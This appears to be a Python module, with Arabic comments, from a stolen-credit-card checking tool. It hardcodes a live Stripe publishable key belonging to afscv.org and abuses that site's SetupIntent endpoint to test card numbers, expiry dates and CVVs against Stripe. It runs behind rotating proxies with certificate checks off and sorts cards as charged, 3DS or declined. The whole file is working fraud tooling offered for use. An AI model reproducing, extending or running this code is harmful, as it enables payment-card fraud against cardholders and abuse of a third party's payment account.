"""afscv_engine.py — بوابة Stripe SetupIntent عبر afscv.org.
نسخة نظيفة من كود afscv الأصلي.
ترجع dict موحد: {status, card, message, elapsed, proxy, site}
"""
import asyncio
import re
import time

import requests

requests.packages.urllib3.disable_warnings()

SITE = "afscv.org"
GATE_NAME = "Stripe SetupIntent"

STRIPE_KEY = (
    "pk_live_51F0EDvB1Ma5SOvilMZe4TNFodNsWG1JYYPHSGiDvRYkKEHFRfxWZx540KUSbS23ypfSNvDJyq06kakMaPw5QGhMX00VdgIt50x"
)


def mask(card):
    s = re.sub(r"\D", "", str(card or ""))
    if len(s) < 8:
        return s or "-"
    return f"{s[:4]}****{s[-4:]}"


def parse_card(raw):
    """يقبل كل التنسيقات ويرجع dict {cc, mm, yy, cvv} أو None."""
    if not raw:
        return None
    s = str(raw).strip()
    if not s or s.startswith("#"):
        return None
    s = re.sub(r"[\s,;:/|\\\-]+", "|", s)
    parts = [p.strip() for p in s.split("|") if p.strip()]
    if len(parts) < 4:
        return None
    cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
    cc = re.sub(r"\D", "", cc)
    if not cc.isdigit() or not 13 <= len(cc) <= 19:
        return None
    if not mm.isdigit():
        return None
    m = int(mm)
    if not 1 <= m <= 12:
        return None
    mm = f"{m:02d}"
    if not yy.isdigit():
        return None
    if len(yy) == 4:
        yy = yy[2:]
    elif len(yy) == 1:
        yy = "0" + yy
    elif len(yy) != 2:
        return None
    cvv = re.sub(r"\D", "", cvv)
    if len(cvv) not in (3, 4):
        return None
    return {"cc": cc, "mm": mm, "yy": yy, "cvv": cvv}


def _setup_proxies(proxy):
    if not proxy:
        return None
    p = str(proxy).strip()
    if p.startswith("http://") or p.startswith("https://"):
        return {"http": p, "https": p}
    if p.count(":") == 3:
        ip, port, u, pw = p.split(":")
        purl = f"http://{u}:{pw}@{ip}:{port}"
        return {"http": purl, "https": purl}
    return {"http": f"http://{p}", "https": f"http://{p}"}


class AfscvChecker:
    """واجهة async موحدة مع engine.ShopifyChecker."""

    async def check(self, cc, mm, yy, cvv, proxy=None, log=None):
        try:
            return await asyncio.wait_for(
                asyncio.to_thread(self._sync_check, cc, mm, yy, cvv, proxy, log),
                timeout=90.0
            )
        except asyncio.TimeoutError:
            return {
                "status": "ERROR",
                "card": mask(cc),
                "message": "انتهت المهلة (90s)",
                "price": None,
                "order": None,
                "elapsed": 90,
                "proxy": proxy or "direct",
                "site": SITE,
            }

    def _sync_check(self, cc, mm, yy, cvv, proxy, log):
        t0 = time.time()
        result = {
            "status": "ERROR",
            "card": mask(cc),
            "message": "",
            "price": None,
            "order": None,
            "elapsed": 0,
            "proxy": proxy or "direct",
            "site": SITE,
        }

        def _log(msg):
            if log:
                try:
                    log(msg)
                except Exception:
                    pass

        session = requests.Session()
        session.verify = False
        session.headers.update({
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                          "AppleWebKit/537.36 (KHTML, like Gecko) "
                          "Chrome/122.0.0.0 Safari/537.36",
            "accept-language": "en-US,en;q=0.9",
        })
        proxies = _setup_proxies(proxy)
        if proxies:
            session.proxies.update(proxies)

        try:
            # 1) الحصول على SetupIntent من الموقع
            url1 = (f"https://www.{SITE}/_public/Components/Commerce/"
                    "Configuration/PaymentMethods/Methods/CreditCard/"
                    "Gateways/Stripe/setup_intent.php")

            r1 = session.post(url1, data='{"payment_method_id":6}', timeout=30)
            if r1.status_code != 200:
                result["message"] = f"فشل SetupIntent: HTTP {r1.status_code}"
                result["elapsed"] = int(time.time() - t0)
                return result

            try:
                r1j = r1.json()
            except Exception:
                result["message"] = "رد SetupIntent غير JSON"
                result["elapsed"] = int(time.time() - t0)
                return result

            if "error" in r1j:
                err = r1j.get("error") or {}
                msg = err.get("code") or err.get("message") or "error"
                result["status"] = "DECLINED"
                result["message"] = str(msg)
                result["elapsed"] = int(time.time() - t0)
                return result

            seti = r1j.get("id")
            secret = r1j.get("client_secret")
            if not seti or not secret:
                result["message"] = "SetupIntent ناقص (id/secret)"
                result["elapsed"] = int(time.time() - t0)
                return result

            _log(f"seti: {seti}")

            # 2) تأكيد SetupIntent (هنا الفحص الحقيقي)
            url2 = f"https://api.stripe.com/v1/setup_intents/{seti}/confirm"
            data = {
                "payment_method_data[type]": "card",
                "payment_method_data[billing_details][name]": "Sam Smith",
                "payment_method_data[card][number]": cc,
                "payment_method_data[card][cvc]": cvv,
                "payment_method_data[card][exp_month]": mm,
                "payment_method_data[card][exp_year]": "20" + yy,
                "payment_method_data[guid]": "d2f1afe2-277e-40da-8408-5ef25ae9b1a1",
                "payment_method_data[muid]": "f197fbad-91a1-4baf-b100-b4df1f809487",
                "expected_payment_method_type": "card",
                "use_stripe_sdk": "true",
                "key": STRIPE_KEY,
                "client_secret": secret,
            }

            r2 = session.post(url2, data=data, timeout=30)
            text = r2.text or ""
            _log(f"confirm: {text[:200]}")

            lower = text.lower()

            # 3) تحليل النتيجة
            if '"status": "succeeded"' in text or '"status":"succeeded"' in text:
                result["status"] = "CHARGED"
                result["message"] = "Approved ✅"
                result["elapsed"] = int(time.time() - t0)
                return result

            if "requires_action" in text:
                result["status"] = "3DS"
                result["message"] = "3D Secure required"
                result["elapsed"] = int(time.time() - t0)
                return result

            # محاولة استخراج رمز Stripe
            if "error" in text:
                try:
                    err = (r2.json() or {}).get("error", {}) or {}
                except Exception:
                    err = {}
                code = err.get("code", "") or ""
                decline = err.get("decline_code", "") or ""
                msg = err.get("message", "") or ""
                final = decline or code or msg or "DECLINED"
                result["status"] = "DECLINED"
                result["message"] = str(final)
                result["elapsed"] = int(time.time() - t0)
                return result

            # رسائل شائعة بدون JSON
            if "incorrect_cvc" in lower:
                result["message"] = "INCORRECT_CVC"
            elif "incorrect_number" in lower:
                result["message"] = "INCORRECT_NUMBER"
            elif "expired_card" in lower:
                result["message"] = "EXPIRED_CARD"
            elif "insufficient_funds" in lower:
                result["message"] = "INSUFFICIENT_FUNDS"
            elif "generic_decline" in lower:
                result["message"] = "GENERIC_DECLINE"
            elif "card_declined" in lower:
                result["message"] = "CARD_DECLINED"
            elif "pickup_card" in lower:
                result["message"] = "PICKUP_CARD"
            elif "restricted_card" in lower:
                result["message"] = "RESTRICTED_CARD"
            else:
                result["message"] = "DECLINED"

            result["status"] = "DECLINED"
            result["elapsed"] = int(time.time() - t0)
            return result

        except requests.Timeout:
            result["message"] = "مهلة"
        except requests.ConnectionError:
            result["message"] = "فشل الاتصال"
        except requests.ProxyError:
            result["message"] = "خطأ بروكسي"
        except Exception as e:
            result["message"] = f"خطأ: {type(e).__name__}"

        result["elapsed"] = int(time.time() - t0)
        return result
